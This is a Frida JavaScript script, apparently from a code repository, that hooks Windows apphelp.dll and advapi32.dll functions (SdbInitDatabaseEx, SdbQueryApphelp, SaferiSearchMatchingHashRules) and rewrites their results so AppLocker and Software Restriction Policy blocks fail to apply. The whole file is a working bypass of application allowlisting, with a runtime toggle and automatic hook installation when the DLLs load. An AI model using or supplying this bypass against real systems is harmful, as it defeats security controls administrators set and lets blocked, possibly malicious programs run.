/*
 * AppLocker / SRP shim bypass — suppresses apphelp shim database lookups and
 * SAfer hash-rule matching so policy blocks do not resolve.
 * Hooks apphelp SdbInitDatabaseEx / SdbQueryApphelp and advapi32
 * SaferiSearchMatchingHashRules; rewrites results to "no block".
 * RPC: setEnabled(bool) / isEnabled()
 * Target: apphelp.dll, advapi32.dll
 * Tested: Frida 16+, Windows 10/11 x64
 * License: see repo LICENSE
 */
"use strict";

const TARGET_PROCESS = null;
let enabled = true;

function allowed() {
    return !TARGET_PROCESS || !!(Process.mainModule && TARGET_PROCESS.test(Process.mainModule.name));
}

function findExport(mods, name) {
    for (const m of mods) {
        let mod = null;
        try { mod = Process.getModuleByName(m); } catch (_) { continue; }
        try { return mod.getExportByName(name); } catch (_) {
            try { const p = mod.findExportByName(name); if (p) return p; } catch (e) {
                console.log(`[!] applocker lookup ${name}: ${e.message}`);
            }
        }
    }
    return null;
}

function install() {
    if (install.done) return true;
    let ok = false;

    const pInit = findExport(["apphelp.dll"], "SdbInitDatabaseEx");
    if (pInit) {
        Interceptor.attach(pInit, {
            onLeave(r) {
                if (!enabled) return;
                console.log("[applocker] SdbInitDatabaseEx -> NULL (shim DB disabled)");
                r.replace(ptr(0));
            }
        });
        ok = true;
    }

    const pQuery = findExport(["apphelp.dll"], "SdbQueryApphelp");
    if (pQuery) {
        Interceptor.attach(pQuery, {
            onEnter(a) {
                try { this.exe = a[1].isNull() ? "" : (a[1].readUtf16String(260) || ""); }
                catch (_) { this.exe = ""; }
            },
            onLeave(r) {
                if (!enabled) return;
                console.log(`[applocker] SdbQueryApphelp(${this.exe}) -> FALSE`);
                r.replace(ptr(0));
            }
        });
        ok = true;
    }

    const pHash = findExport(["advapi32.dll"], "SaferiSearchMatchingHashRules");
    if (pHash) {
        Interceptor.attach(pHash, {
            onLeave(r) {
                if (!enabled) return;
                console.log("[applocker] SaferiSearchMatchingHashRules -> FALSE");
                r.replace(ptr(0));
            }
        });
        ok = true;
    }

    if (ok) {
        install.done = true;
        console.log("[*] AppLocker / SRP hooks installed.");
    }
    return ok;
}

rpc.exports = {
    setEnabled(v) { enabled = !!v; },
    isEnabled() { return enabled; }
};

if (!allowed()) {
    console.log("[-] Not target process, refusing.");
} else if (!install() && Process.attachModuleObserver) {
    Process.attachModuleObserver({
        onAdded(m) {
            if (/^(apphelp|advapi32)\.dll$/i.test(m.name)) install();
        }
    });
}
